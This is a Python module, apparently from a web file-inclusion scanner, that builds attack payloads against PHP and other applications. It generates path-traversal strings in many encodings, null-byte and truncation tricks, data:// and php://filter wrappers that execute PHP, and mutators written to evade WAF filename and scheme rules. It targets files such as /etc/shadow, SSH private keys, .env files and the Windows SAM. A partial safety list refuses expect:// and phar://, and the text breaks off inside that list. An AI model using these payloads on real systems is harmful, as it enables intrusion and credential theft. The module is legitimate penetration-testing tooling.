"""Every string this tool will send, and the rule that stops it sending more.

The payload space for file inclusion is effectively infinite - eight traversal
depths times nine separator spellings times six encodings times five
suffix defeats times forty candidate files is already sixty thousand requests
per parameter, and a scanner that sends them is a scanner nobody runs twice.

So this file is organised around *narrowing* rather than enumerating:

  * `probe_set()` is the opening sweep.  A dozen payloads, each one a
    different **class** of bug rather than a different depth of the same one:
    plain traversal, absolute path, non-recursive stripping, single and double
    URL encoding, overlong UTF-8, backslash, a PHP wrapper, and the Windows
    equivalents.  One of them lands or the parameter is not a file sink.

  * `derived()` is what runs afterwards.  Once the sink's own error message
    has leaked the directory it prepends and the extension it appends
    (`signatures.concatenation`), the exact payload is *computed* - the right
    depth, the right suffix defeat - instead of searched for.

  * `expand()` is the fallback when the sink is silent.  It walks the matrix
    in payoff order, and it is the only part of the tool that can get
    expensive.

The safety guard at the bottom is not decoration.  Two of the published
LFI-to-RCE routes - `expect://` and the pearcmd gadget - execute a command or
write a file on the target, and `phar://` triggers deserialisation of
attacker-chosen objects.  None of them are needed to *prove* the bug, so none
of them are reachable without the operator asking twice.
"""
import base64
import re
import string
from functools import lru_cache
from urllib.parse import quote, unquote

from . import signatures
from .signatures import ANY, UNIX, WINDOWS

# --------------------------------------------------------------- the files --
# Probe files in the order a hunter actually tries them: the one that is
# readable on every host first, then the ones that carry the most impact.
UNIX_PROBES = [
    '/etc/passwd',
    '/proc/self/environ',
    '/etc/hosts',
    '/proc/version',
    '/etc/os-release',
    '/proc/self/cmdline',
    '/etc/group',
    '/proc/self/status',
    '/etc/issue',
]

WINDOWS_PROBES = [
    'C:/Windows/win.ini',
    'C:/Windows/System32/drivers/etc/hosts',
    'C:/Windows/system.ini',
    'C:/boot.ini',
    'C:/Windows/php.ini',
]

# Files worth reading *after* a read is already proven, to show reach.  These
# are never used to establish a finding - only to describe how far it goes.
UNIX_IMPACT = [
    '/proc/self/environ',
    '/etc/shadow',
    '/proc/net/tcp',
    '/etc/crontab',
    '/etc/fstab',
    '/etc/nginx/nginx.conf',
    '/etc/apache2/apache2.conf',
    '/etc/mysql/my.cnf',
    '/root/.ssh/id_rsa',
    '/home/www-data/.ssh/id_rsa',
    '/var/www/.env',
]

WINDOWS_IMPACT = [
    'C:/Windows/php.ini',
    'C:/inetpub/wwwroot/web.config',
    'C:/Windows/repair/SAM',
    'C:/Windows/System32/inetsrv/config/applicationHost.config',
]

# Application files worth pulling through a read wrapper once one works.  A
# relative name is used deliberately: it resolves against the including
# script's own directory, so it needs no traversal depth at all.
SOURCE_FILES = [
    'index.php', 'config.php', 'configuration.php', 'settings.php',
    'wp-config.php', 'config/database.php', 'app/etc/env.php',
    '.env', 'config.inc.php', 'includes/config.php', 'db.php',
    'application/config/database.php', 'sites/default/settings.php',
]

# Web-server logs.  Reading one is its own finding: access logs carry session
# tokens for any application that ever accepted one in a query string, which
# is the whole of the TRUfusion chain.
LOG_PATHS = [
    '/var/log/apache2/access.log',
    '/var/log/apache2/error.log',
    '/var/log/apache/access.log',
    '/var/log/httpd/access_log',
    '/var/log/httpd/error_log',
    '/var/log/nginx/access.log',
    '/var/log/nginx/error.log',
    '/usr/local/apache2/logs/access_log',
    '/var/log/vsftpd.log',
    '/var/log/auth.log',
    '/var/log/mail.log',
    'C:/xampp/apache/logs/access.log',
    'C:/xampp/apache/logs/error.log',
    'C:/wamp/logs/access.log',
    'C:/inetpub/logs/LogFiles/W3SVC1/u_ex.log',
]

# Gadget files whose mere *presence* upgrades a read to code execution.  They
# are only ever read, never invoked: finding pearcmd.php on the host is the
# report's escalation argument, and running it would write to the target.
GADGETS = [
    ('/usr/local/lib/php/pearcmd.php', 'pearcmd.php',
     'the PEAR command shell, present by default in the official PHP Docker '
     'images; with register_argc_argv on it turns this inclusion into '
     'arbitrary file write and therefore remote code execution'),
    ('/usr/share/php/pearcmd.php', 'pearcmd.php', 'the PEAR command shell'),
    ('/usr/local/lib/php/PEAR.php', 'PEAR.php',
     'the PEAR runtime, which implies pearcmd.php is installed alongside it'),
    ('/usr/share/doc/libphp-jpgraph-examples/examples/show-source.php',
     'jpgraph show-source.php',
     'a local gadget that reads arbitrary files, reachable on Debian hosts '
     'through the Apache DocumentRoot confusion described by Orange Tsai'),
]


def probes_for(os_family=None):
    if os_family == WINDOWS:
        return list(WINDOWS_PROBES)
    if os_family == UNIX:
        return list(UNIX_PROBES)
    return UNIX_PROBES[:4] + WINDOWS_PROBES[:2]


def impact_for(os_family=None):
    if os_family == WINDOWS:
        return list(WINDOWS_IMPACT)
    return list(UNIX_IMPACT)


# ----------------------------------------------------------- the traversal --
# Each separator style is a different server-side defect, and the comment says
# which one, because that is what goes in the report.
SEPARATORS = [
    ('plain', '../',
     'no filtering of dot-dot-slash at all'),
    ('backslash', '..\\',
     'a Windows path separator, unhandled by a filter written for forward '
     'slashes'),
    ('nested', '....//',
     'traversal sequences stripped once and non-recursively: removing the '
     'inner "../" from "....//" leaves "../" behind'),
    ('nested-back', '....\\/',
     'the same non-recursive strip, reached with a mixed separator'),
    ('doubled', '..//',
     'a filter that collapses repeated slashes after it checks for "../"'),
    ('many-slash', '..///////',
     'the same collapse, with enough separators to survive several passes'),
    ('encoded-slash', '..%2f',
     'the separator percent-encoded, decoded by the platform after the filter '
     'has already run'),
    ('encoded-back', '..%5c',
     'an encoded Windows separator'),
    ('encoded-dots', '%2e%2e%2f',
     'the whole sequence percent-encoded'),
    ('double-encoded', '..%252f',
     'double percent-encoding: one decode happens in the framework and the '
     'second inside the vulnerable component, so the filter in between never '
     'sees a slash'),
    ('double-encoded-dots', '%252e%252e%252f',
     'the whole sequence double-encoded'),
    ('overlong-utf8', '..%c0%af',
     'an overlong UTF-8 encoding of "/" accepted by a permissive decoder'),
    ('overlong-dots', '%c0%ae%c0%ae/',
     'overlong UTF-8 encodings of the dots'),
    # `..%u2215` - the 16-bit unicode escape some IIS and Java stacks decode -
    # used to be here and is deliberately gone.  It only works if the *server*
    # decodes it out of the raw request line, and `%u2215` is not a
    # well-formed percent-escape, so urllib3 escapes the percent sign on the
    # way out and it arrives as `%25u2215`: the server sees literal text, the
    # payload cannot do what it says, and the report would describe a
    # technique that never left the machine.  Sending it needs a transport
    # that writes the request line itself, which this tool does not have.
    ('slash-backslash', '/%5c../',
     'a mixed sequence that survives filters keyed on either separator alone'),
    ('semicolon', '..;/',
     'a path parameter segment, which several Java containers strip after '
     'routing'),
]

# Which styles to try first when nothing is known: one per defect family,
# ordered by how often each one is the answer.
#
# `encoded-dots` and `double-encoded-dots` carry the *dots* encoded as well as
# the separator, and they are here because nothing else in the list survives a
# filter that strips ".." in a loop - every trick built out of literal dots
# collapses to nothing after two passes, and `..%2f` still contains a literal
# "..".  They were in the table before and unreachable in practice: the
# transport decoded `%2e` back to a dot before the request left the machine,
# so both spellings arrived as the plain traversal that had already been
# refused.  See `http.Requester._raw_send`.
FAST_STYLES = ['plain', 'nested', 'encoded-slash', 'double-encoded',
               'backslash', 'overlong-utf8', 'encoded-dots',
               'double-encoded-dots']

SEPARATOR_BY_NAME = {name: (sep, why) for name, sep, why in SEPARATORS}

FAST_DEPTHS = (8, 6, 4, 10, 3, 2, 1, 5, 7, 9)


# ----------------------------------------------------- spelling the *name* --
# Every separator style above answers "how do I get out of the directory?".
# These answer a different question - "how do I ask for this file without
# writing its name?" - and they are what gets past the rule sets that allow
# traversal through and match on the interesting filenames instead.  A rule
# for `etc/passwd`, `win.ini` or `passwd` is on every default WAF policy
# there is, and against one of those an otherwise perfect traversal is
# refused for the last eleven characters of the payload.
#
# Each one has to open the *same file*, or the control request built from it
# is answering a different question:
#
#   /etc/./passwd   the kernel resolves "." away; a rule matching the literal
#                   string "etc/passwd" never sees it
#   /etc//passwd    the same, with a separator the kernel collapses
#   /etc/%70asswd   one character percent-encoded.  The application decodes
#                   the value before it opens the file; a rule matching the
#                   raw request does not.  This is the one that needs the
#                   transport to stop rewriting - `requests` used to turn
#                   %70 back into "p" before it left the machine.
#   /etc/%2570asswd the same for an application that decodes twice
NAME_DEFEATS = [
    ('dot-segment',
     'a current-directory segment inside the path: the kernel resolves it '
     'away and opens the same file, while a filter matching the literal '
     'filename no longer matches'),
    ('double-slash',
     'a repeated separator inside the path, which the filesystem collapses '
     'and a filename rule does not'),
    ('encoded-char',
     'one character of the filename percent-encoded: the application decodes '
     'the value before opening the file, so it opens the same one, while a '
     'rule matching the request as it arrived does not match'),
    ('double-encoded-char',
     'the same character double-encoded, for an application that decodes its '
     'input twice'),
]
NAME_DEFEAT_NAMES = [name for name, _why in NAME_DEFEATS]
NAME_DEFEAT_WHY = dict(NAME_DEFEATS)

# The name defeats that survive a place nothing percent-decodes.
_VERBATIM_NAME_DEFEATS = ('dot-segment', 'double-slash')


def name_defeats_for_place(place):
    if place not in VERBATIM_PLACES:
        return list(NAME_DEFEAT_NAMES)
    return list(_VERBATIM_NAME_DEFEATS)


def spell_name(path, kind=None):
    """`path`, rewritten so a filename rule misses it and the file does not.

    Returns the path unchanged for an unknown defeat or one it cannot apply,
    so a caller can ask for any spelling without checking first.
    """
    text = str(path or '')
    if not kind or not text:
        return text
    head, sep, tail = text.rpartition('/')
    if not sep:
        head, tail = '', text
    if not tail:
        return text
    if kind == 'dot-segment':
        return '%s/./%s' % (head, tail) if head else './' + tail
    if kind == 'double-slash':
        return '%s//%s' % (head, tail) if head else text
    if kind in ('encoded-char', 'double-encoded-char'):
        match = re.search(r'[A-Za-z]', tail)
        if not match:
            return text
        index = match.start()
        code = '%%%02x' % ord(tail[index])
        if kind == 'double-encoded-char':
            code = '%25' + code[1:]
        tail = tail[:index] + code + tail[index + 1:]
        return '%s/%s' % (head, tail) if head else tail
    return text


def traversal(target_path, depth=8, style='plain', prefix='',
              suffix_defeat=None, keep_dir=False, place=None,
              name_defeat=None, extension=None):
    """One traversal payload.

    `target_path` is an absolute path.  It is made relative here so the
    separator style applies to the whole string: `/etc/passwd` with the
    backslash style has to become `..\\..\\etc\\passwd`, not a mix.
    """
    separator, _why = SEPARATOR_BY_NAME.get(style, ('../', ''))
    # The name is spelled first, so whatever the separator style does to the
    # slashes happens to the whole string and the payload stays internally
    # consistent.
    body = _strip_root(spell_name(target_path, name_defeat))
    if style in ('backslash', 'encoded-back'):
        body = body.replace('/', '\\' if style == 'backslash' else '%5c')
    elif style == 'encoded-slash':
        body = body.replace('/', '%2f')
    elif style == 'encoded-dots':
        body = body.replace('/', '%2f')
    elif style in ('double-encoded', 'double-encoded-dots'):
        body = body.replace('/', '%252f')
    elif style == 'overlong-utf8':
        body = body.replace('/', '%c0%af')

    payload = (separator * max(0, depth)) + body
    if keep_dir:
        # Some checks require the path to *start* inside the expected
        # directory; a non-existent first segment satisfies that and is
        # then traversed straight back out of.
        payload = 'a/' + payload
    if prefix:
        payload = prefix + payload
    if suffix_defeat:
        payload = apply_suffix_defeat(payload, suffix_defeat, place,
                                      extension=extension)
    return payload


def _strip_root(path):
    text = str(path or '').replace('\\', '/')
    text = re.sub(r'^[A-Za-z]:/', '', text)
    return text.lstrip('/')


# ------------------------------------------------------- appended suffixes --
# What to do when the application glues an extension onto the value.  Each
# entry says what has to be true of the target for it to work, because a
# report that claims "null byte injection" against PHP 8 is a report that
# comes back rejected.
SUFFIX_DEFEATS = [
    ('null-byte', 'a null byte truncates the string inside the C library call '
                  'that opens the file (PHP before 5.4)'),
    ('null-byte-encoded', 'the same truncation, with the null byte '
                          'double-encoded to survive one decode'),
    ('truncate-dot', 'path truncation: PHP discards a path longer than 4096 '
                     'bytes, and "/etc/passwd/././././..." resolves to '
                     '/etc/passwd before the appended extension is reached '
                     '(PHP before 5.3)'),
    ('truncate-slash', 'the same truncation using trailing slashes'),
    ('question', 'the path is treated as a URL by the component that opens '
                 'it, so everything after "?" is discarded'),
    ('hash', 'the same URL treatment, with a fragment delimiter'),
    ('newline', 'a newline ends the path for the component that consumes it'),
    ('semicolon', 'a path parameter segment absorbs the appended extension'),
    # The two below are the mirror image of every defeat above.  Those answer
    # "the application *appends* an extension"; these answer "the application
    # *demands* one".  An allow-list that checks the value ends in ".php" is
    # not defeated by appending %00 - that makes the value end in a null byte
    # and fails the check.  The null has to go in the middle: the allow-list
    # reads a string ending in ".php" and the C call that opens the file stops
    # at the null byte, so the two look at different strings.
    ('ext-nullbyte', 'the value has to end in an extension the application '
                     'accepts, so the null byte goes before it rather than '
                     'after: the allow-list sees a string ending in the '
                     'required extension and the open() call stops at the '
                     'null (PHP before 5.4)'),
    ('ext-nullbyte-encoded', 'the same, with the null byte double-encoded to '
                             'survive one decode'),
]
SUFFIX_NAMES = [name for name, _ in SUFFIX_DEFEATS]
SUFFIX_WHY = dict(SUFFIX_DEFEATS)


# Places whose values the server percent-decodes before the application sees
# them.  A query string, a path segment and a form-urlencoded body are all
# decoded; a JSON or XML body is **not** - it is delivered verbatim.  So
# `..%2f` and `%00` are real payloads in the first group and inert text in the
# second, and sending them there wastes the budget on requests that could
# never work while the traversal that *would* work is never tried.
VERBATIM_PLACES = ('json', 'xml')


def styles_for_place(place):
    """The separator spellings that can arrive intact at `place`."""
    if place not in VERBATIM_PLACES:
        return [name for name, _sep, _why in SEPARATORS]
    # No percent-decoding happens, so only the raw spellings survive.
    return [name for name, separator, _why in SEPARATORS
            if '%' not in separator]


def defeats_for_place(place):
    """The appended-extension defeats that can arrive intact at `place`."""
    if place not in VERBATIM_PLACES:
        return list(SUFFIX_NAMES)
    # A JSON string can still carry a null byte or a newline - as \\u0000 and
    # \\n - so those defeats survive; they just cannot be spelled %00 here.
    return ['null-byte', 'ext-nullbyte', 'newline', 'truncate-dot',
            'truncate-slash', 'semicolon']


def apply_suffix_defeat(payload, kind, place=None, extension=None):
    literal = place in VERBATIM_PLACES
    if kind in ('ext-nullbyte', 'ext-nullbyte-encoded'):
        wanted = str(extension or '.php')
        if not wanted.startswith('.'):
            wanted = '.' + wanted
        if kind == 'ext-nullbyte-encoded':
            return payload + '%2500' + wanted
        return payload + ('\x00' if literal else '%00') + wanted
    if kind == 'null-byte':
        # A real NUL where the value is delivered verbatim: `json.dumps`
        # escapes it to \\u0000 and the application receives one byte.  The
        # percent form would arrive as three characters of text.
        return payload + ('\x00' if literal else '%00')
    if kind == 'newline':
        return payload + ('\n' if literal else '%0a')
    if kind == 'null-byte-encoded':
        return payload + '%2500'
    # Both forms have to push the *whole* path past 4096 bytes on their own,
    # because the directory the application prepends is not known when the
    # payload is built.  2100 pairs and 4200 slashes are both 4200 characters.
    if kind == 'truncate-dot':
        return payload + '/.' * 2100
    if kind == 'truncate-slash':
        return payload + '/' * 4200
    if kind == 'question':
        return payload + '%3f'
    if kind == 'hash':
        return payload + '%23'
    if kind == 'semicolon':
        return payload + ';'
    return payload


# ---------------------------------------------------------------- wrappers --
def filter_read(path, double=False):
    from .filterchain import read_chain
    return read_chain(path, double=double)


def data_echo(marker, base64_encoded=True, suffix=''):
    """A data:// URI whose content is PHP that prints `marker`.

    Base64 by default for one reason that matters to the gate: the marker is
    then **not present in the request as text**, so a response containing it
    cannot be an echo of the parameter.  `suffix` appends junk that base64
    ignores, which is the matan-h trick for an extension whitelist.
    """
    import base64 as _b64
    code = "<?=%r;?>" % str(marker)
    code = code.replace('"', "'")
    if not base64_encoded:
        return 'data://text/plain,' + quote(code, safe='')
    blob = _b64.b64encode(code.encode()).decode().rstrip('=')
    return 'data://text/plain;base64,%s%s' % (blob, suffix)


def data_plain(text):
    """The control for `data_echo`: the same wrapper carrying plain text.

    If this comes back, the application is *printing* the wrapper's content,
    not executing it, and the data:// execution claim is dead.
    """
    return 'data://text/plain,' + quote(str(text), safe='')


def filter_b64_bypass(marker, suffix='.php'):
    """php://filter + data:// + base64, the one-bypass-to-rule-them-all form.

    convert.base64-decode ignores every character that is not base64, so a
    required extension can be appended *inside* the blob and the decode still
    produces clean PHP.  Requires allow_url_include, same as data:// alone.
    """
    import base64 as _b64
    code = "<?=%r;?>" % str(marker)
    code = code.replace('"', "'")
    blob = _b64.b64encode(code.encode()).decode().rstrip('=')
    return ('php://filter/convert.base64-decode/resource='
            'data://plain/text,%s+%s' % (blob, suffix.lstrip('.')))


# Wrappers this tool will not send.  Each one is a published technique and
# each one changes the target.
FORBIDDEN_WRAPPERS = {
    'expect': 'expect:// runs a shell command on the target',
    'phar': 'phar:// deserialises attacker-chosen objects, with effects that '
            'depend on classes we cannot see',
    'zip': 'zip:// and rar:// require a file to be uploaded first',
    'rar': 'zip:// and rar:// require a file to be uploaded first',
    'ogg': 'ogg:// writes to an audio stream',
    'ssh2': 'ssh2:// opens an outbound authenticated connection',
    'compress.zlib': 'the zlib wrapper is only useful here in combination '
                     'with a temp-file race that this tool does not run',
}


# --------------------------------------------------------------------- rfi --
def rfi_forms(url):
    """Remote inclusion spellings for one callback URL.

    Nothing here is a proof on its own: a hit means the *server* fetched our
    URL, which the collector sees.  Execution is only claimed when the marker
    the remote file prints comes back in the response.
    """
    stripped = url.split('://', 1)[-1]
    return [
        ('plain', url),
        ('no-scheme', '//' + stripped),
        ('null-byte', url + '%00'),
        ('question', url + '%3f'),
        ('double-encoded-scheme',
         url.split('://')[0] + ':%252f%252f' + stripped),
        ('uppercase-scheme', url.replace('http://', 'HTTP://', 1)),
    ]


# ------------------------------------------------------------- probe sweeps --
def probe_set(os_family=None, path='/etc/passwd',
              win_path='C:/Windows/win.ini', place=None):
    """The opening sweep: one payload per class of defect.

    This is the *only* source of payloads when the sink says nothing about
    its own failures - which is the normal case on a production host, where
    `display_errors` is off.  It therefore has to cover every defect class on
    its own, and an earlier version did not: it tried one depth and no
    appended-extension defeat at all, so `include('pages/' . $page .
    '.php')` with errors suppressed - the single most common shape there is -
    was missed unless the operator passed `--deep`.

    Two things keep it small anyway:

      * traversal past the root clamps at the root, on Linux and on Windows
        alike, so one deep payload covers every shallower layout.  Depth 8
        handles an include up to eight directories down and depth 16 handles
        the rest; there is no need to walk 1..8.
      * the suffix defeats are tried against the *one* style most likely to
        be reaching the filesystem, not against the whole matrix.

    Returns a list of (payload, style, depth, note).
    """
    out = []
    unix = os_family in (None, ANY, UNIX)
    windows = os_family in (None, ANY, WINDOWS)
    allowed = set(styles_for_place(place))

    if unix:
        out.append((path, 'absolute', 0,
                    'the value is used as a path with nothing prepended - or '
                    'the language discards the prefix when the value is '
                    'absolute, as os.path.join does in Python'))
        for style in [s for s in FAST_STYLES if s in allowed]:
            out.append((traversal(path, 8, style, place=place), style, 8,
                        SEPARATOR_BY_NAME[style][1]))
        out.append((traversal(path, 16, 'plain', place=place), 'plain', 16,
                    'the include sits more than eight directories down; '
                    'traversal past the root clamps at the root, so one '
                    'deeper payload covers every deeper layout too'))
        out.append((traversal(path, 8, 'plain', keep_dir=True, place=place),
                    'plain', 8,
                    'the check requires the path to begin inside the expected '
                    'directory'))
        # The appended-extension defeats.  Without these, an application that
        # glues ".php" on and says nothing when it fails is invisible at the
        # default level, and that is most of them.
        for defeat in [d for d in ('null-byte', 'question', 'truncate-dot',
                                   'semicolon')
                       if d in defeats_for_place(place)]:
            out.append((traversal(path, 8, 'plain', suffix_defeat=defeat,
                                  place=place), 'plain', 8,
                        'the application appends an extension; %s'
                        % SUFFIX_WHY[defeat]))
        # The other half of the extension problem: an allow-list that demands
        # one.  Appending %00 makes the value end in a null and fails that
        # check, so the null has to go before the extension instead.  Two
        # spellings cover the overwhelming majority of allow-lists.
        if 'ext-nullbyte' in defeats_for_place(place):
            for wanted in ('.php', '.jpg'):
                out.append((traversal(path, 8, 'plain',
                                      suffix_defeat='ext-nullbyte',
                                      place=place, extension=wanted),
                            'plain', 8,
                            'the application requires the value to end in '
                            '"%s"; %s' % (wanted, SUFFIX_WHY['ext-nullbyte'])))
        # Spellings of the *filename*.  A rule set that lets a traversal
        # through and matches on "passwd" or "win.ini" instead is the single
        # most common thing standing between a working payload and an empty
        # scan, and none of the separator styles above touch it.
        for kind in name_defeats_for_place(place):
            out.append((traversal(path, 8, 'plain', place=place,
                                  name_defeat=kind), 'plain', 8,
                        'the filename is spelled another way; %s'
                        % NAME_DEFEAT_WHY[kind]))
        # A second file, in case /etc/passwd is the one thing the process
        # cannot read - a chroot, or open_basedir pointed somewhere else.
        out.append((traversal('/proc/self/environ', 8, 'plain', place=place),
                    'plain', 8,
                    'the account database may be unreadable where the '
                    'process environment is not'))
        out.append((filter_read(path), 'wrapper', 0,
                    'the php:// wrapper family is reachable'))
    if windows:
        out.append((win_path, 'absolute', 0, 'an absolute Windows path'))
        for style in [s for s in ('backslash', 'plain', 'encoded-back')
                      if s in allowed]:
            out.append((traversal(win_path, 8, style, place=place), style, 8,
                        SEPARATOR_BY_NAME[style][1]))
        if 'null-byte' in defeats_for_place(place):
            out.append((traversal(win_path, 8, 'backslash',
                                  suffix_defeat='null-byte', place=place),
                        'backslash', 8,
                        'the application appends an extension; %s'
                        % SUFFIX_WHY['null-byte']))
    return out


def derived(path, prefix='', suffix='', place=None):
    """Exact payloads computed from a leaked concatenation.

    This is the part that makes an error message worth having.  `prefix` is
    the directory the application glues on, so the depth is simply the number
    of segments in it; `suffix` is the extension it appends, so the defeats
    are tried against that one payload rather than against the whole matrix.
    """
    out = []
    depth = prefix.replace('\\', '/').strip('/').count('/') + 1 if prefix else 8
    base_styles = ['plain', 'nested', 'encoded-slash', 'double-encoded',
                   'overlong-utf8', 'semicolon']
    if '\\' in prefix or re.match(r'^[A-Za-z]:', prefix):
        base_styles = ['backslash', 'plain', 'encoded-back', 'encoded-slash',
                       'double-encoded']
    allowed = set(styles_for_place(place))
    base_styles = [style for style in base_styles if style in allowed]
    if not base_styles:                                    # pragma: no cover
        base_styles = ['plain']

    # Depth first, style second: the computed depth is the thing the error
    # message actually told us, so every style gets tried at it before any
    # style is tried at a guess.  Grouping the other way round is what lets
    # two rejected styles eat the whole probe budget on an endpoint that
    # filters "../" and nothing else.
    for extra in (0, 1, -1, 2):
        for style in base_styles:
            payload = traversal(path, max(1, depth + extra), style,
                                place=place)
            out.append((payload, style, depth + extra,
                        'the error message named the directory the '
                        'application prepends, so the depth is computed '
                        'rather than guessed'))
    if suffix:
        usable_defeats = [defeat for defeat
                          in ('null-byte', 'question', 'truncate-dot',
                              'newline', 'semicolon', 'hash',
                              'null-byte-encoded')
                          if defeat in defeats_for_place(place)]
        for defeat in usable_defeats:
            payload = traversal(path, depth, base_styles[0],
                                suffix_defeat=defeat, place=place)
            out.append((payload, base_styles[0], depth,
                        'the application appends "%s"; %s'
                        % (suffix, SUFFIX_WHY[defeat])))
        # The leaked extension is also the one an allow-list would demand, so
        # it is tried on the other side of the null byte as well.
        if 'ext-nullbyte' in defeats_for_place(place):
            out.append((traversal(path, depth, base_styles[0],
                                  suffix_defeat='ext-nullbyte', place=place,
                                  extension=suffix), base_styles[0], depth,
                        'the application requires the value to end in "%s"; %s'
                        % (suffix, SUFFIX_WHY['ext-nullbyte'])))
    # The error message says which directory is prepended; it does not say
    # whether a rule set upstream objects to the filename.  One spelling of
    # the name at the computed depth costs three requests and is the
    # difference between a report and an empty scan on a defended host.
    for kind in name_defeats_for_place(place):
        out.append((traversal(path, depth, base_styles[0], place=place,
                              name_defeat=kind), base_styles[0], depth,
                    'the filename is spelled another way; %s'
                    % NAME_DEFEAT_WHY[kind]))
    return out


def expand(path, os_family=None, styles=None, depths=None,
           suffix_defeats=False, keep_dir=True, place=None):
    """The full matrix, walked in payoff order.

    Used only when the sink says nothing at all.  Everything is a generator:
    the engine stops at the first confirmation and the rest is never built.
    """
    allowed = set(styles_for_place(place))
    styles = [style for style
              in (styles or [name for name, _sep, _why in SEPARATORS])
              if style in allowed]
    depths = depths or FAST_DEPTHS
    for style in styles:
        for depth in depths:
            yield (traversal(path, depth, style, place=place), style, depth,
                   SEPARATOR_BY_NAME.get(style, ('', ''))[1])
    if keep_dir:
        for depth in depths[:4]:
            yield (traversal(path, depth, 'plain', keep_dir=True, place=place),
                   'plain', depth,
                   'the check requires the path to begin inside the '
                   'expected directory')
    if suffix_defeats:
        for defeat in defeats_for_place(place):
            for depth in depths[:3]:
                yield (traversal(path, depth, 'plain', suffix_defeat=defeat,
                                 place=place),
                       'plain', depth, SUFFIX_WHY[defeat])
    # The name spellings, against the two styles most likely to be reaching
    # the filesystem.  Last, because they only matter when something upstream
    # is matching on the filename, and first would spend the budget on that
    # possibility before the ordinary one.
    for kind in name_defeats_for_place(place):
        for style in [s for s in ('plain', 'encoded-slash') if s in styles]:
            for depth in depths[:2]:
                yield (traversal(path, depth, style, place=place,
                                 name_defeat=kind),
                       style, depth, NAME_DEFEAT_WHY[kind])


def match_errors(text):
    """File-loading complaints on a page, as (language, function, snippet).

    The baseline layer uses this to remember which sink messages the page
    already carried before this scan sent anything, so that a sentence the
    application prints on its own can never be counted as one a payload
    produced.
    """
    return [(sink.language, sink.function, quoted)
            for sink, quoted in signatures.sink_hits(text)]


# ----------------------------------------------------------- waf mutation --
# Alternative spellings of the *same* request, for when the edge stops the
# first one.  Every mutator here has to preserve what is being asked for -
# the same file, the same traversal depth - because the confirmation gate
# compares the response against a control built from what was actually sent.
# A mutator that changed the target file would make the gate compare two
# different questions.
def _case_scheme(payload):
    """`php://` -> `PhP://`.  Wrapper names are case-insensitive in PHP and
    case-sensitive in most WAF signatures."""
    out = []
    for scheme in ('php://', 'data://', 'file://'):
        if scheme in payload.lower():
            index = payload.lower().index(scheme)
            original = payload[index:index + len(scheme)]
            for form in (scheme[0].upper() + scheme[1:2] + scheme[2].upper()
                         + scheme[3:], scheme.upper(),
                         scheme.capitalize()):
                if form != original:
                    out.append(('scheme-case',
                                payload[:index] + form
                                + payload[index + len(scheme):]))
    return out


def scheme_cases(payload, limit=2):
    """Mixed-case spellings of whatever wrapper scheme `payload` uses.

    A blocklist written as the literal string `php://` or `data://` is one of
    the most common things in front of an application, and PHP resolves a
    stream wrapper case-insensitively - so the technique is not blocked, only
    that spelling of it.  Worth two extra requests once the plain spelling
    has come back with nothing.
    """
    out = []
    for _name, variant in _case_scheme(str(payload or '')):
        if variant not in out:
            out.append(variant)
    return out[:limit]


def match_scheme(sample, payload):
    """Spell `payload`'s wrapper scheme the way `sample` spells it.

    Every technique here proves itself with follow-up requests - a control
    that must fail, a second leg, a repeat with a fresh marker - and those
    are generated fresh rather than derived from the payload that worked.
    Generated fresh means generated lower-case, so against a target that
    blocks the literal string `php://` the probe that got through is followed
    by three that do not, and a proven finding is dropped for want of its own
    control.  Carrying the spelling across is what stops the scan from
    beating the filter and then losing the argument to it.
    """
    text = str(payload or '')
    source = str(sample or '')
    lowered = source.lower()
    for scheme in ('php://', 'data://', 'file://'):
        index = lowered.find(scheme)
        if index < 0:
            continue
        spelled = source[index:index + len(scheme)]
        here = text.lower().find(scheme)
        if here < 0 or text[here:here + len(scheme)] == spelled:
            continue
        text = text[:here] + spelled + text[here + len(scheme):]
    return text


def _upper_hex(payload):
    """`%2f` -> `%2F`.  Some rule sets normalise only lower case.

    Worth little on its own - urllib3 upper-cases a well-formed escape on the
    way out anyway - but it is cheap and it does change a double-encoded
    payload, whose inner escape the transport leaves alone.
    """
    swapped = re.sub(r'%([0-9a-f]{2})',
                     lambda m: '%' + m.group(1).upper(), payload)
    return [('upper-hex', swapped)] if swapped != payload else []


def _name_spellings(payload):
    """The same file, asked for by a name the rule set is not matching.

    This is the mutator for the commonest block there is: a rule set that
    lets the traversal through and refuses the request for naming
    `/etc/passwd`.  No separator trick can help - the separators were never
    the problem - so every one of the other mutators produces another
    variation on a payload that will be refused for the same reason.
    """
    out = []
    for kind in NAME_DEFEAT_NAMES:
        variant = respell(payload, kind)
        if variant:
            out.append(('name-%s' % kind, variant))
    return out


def _dot_noise(payload):
    """`../` -> `.././` and `/etc/` -> `/etc/./`.

    A current-directory segment changes nothing about which file is opened
    and everything about a signature that matches a fixed number of
    traversal sequences.
    """
    out = []
    if '../' in payload:
        out.append(('dot-segments', payload.replace('../', '.././', 1)))
        out.append(('dot-segments-all', payload.replace('../', './../')))
    if '/' in payload:
        out.append(('dot-in-path',
                    re.sub(r'/(?=[^/]+$)', '/./', payload, count=1)))
    return out


def _reencode_separators(payload):
    """Move the separator one level up or down the encoding ladder."""
    out = []
    ladder = [('../', '..%2f'), ('..%2f', '..%252f'),
              ('..%252f', '..%25252f'), ('../', '..%c0%af'),
              ('..\\', '..%5c'), ('..%5c', '..%255c')]
    for plain, encoded in ladder:
        if plain in payload:
            out.append(('separator-%s' % encoded.replace('..', ''),
                        payload.replace(plain, encoded)))
    return out


def _path_parameter(payload):
    """`../` -> `..;/`, which several Java containers strip after routing."""
    if '../' in payload:
        return [('path-parameter', payload.replace('../', '..;/'))]
    return []


def _double_slash(payload):
    if '../' in payload:
        return [('double-slash', payload.replace('../', '..//'))]
    return []


def mutate(payload):
    """Alternative spellings of one payload, best first.

    Shared with the block-detection layer, which re-sends a payload the edge
    stopped.  Order matters more than length: the first form that gets
    through ends the list.
    """
    text = str(payload or '')
    seen = {text}
    out = []
    # `_name_spellings` comes second because a filename rule is the block
    # that none of the separator mutators can do anything about: if that is
    # what stopped the payload, every other form in this list is refused for
    # exactly the same reason, and the bypass layer gives up after three
    # payloads that no form got through.
    for producer in (_reencode_separators, _name_spellings, _case_scheme,
                     _upper_hex, _dot_noise, _double_slash, _path_parameter):
        for name, variant in producer(text):
            if variant and variant not in seen:
                seen.add(variant)
                out.append((name, variant))
    return out


# ------------------------------------------------------------- safety gate --
# Anything that runs a command, writes a file, deserialises an object or
# opens an outbound connection on the target.  A proof of file inclusion does
# not need any of them.
_REFUSED = [
    (re.compile(r'expect://', re.I), 'expect:// executes a shell command'),
    (re.compile(r'phar://', re.I), 'phar:// triggers deserialisation'),
    (re.compile(r'(?:zip|rar|ogg|ssh2|glob)://', re.I),
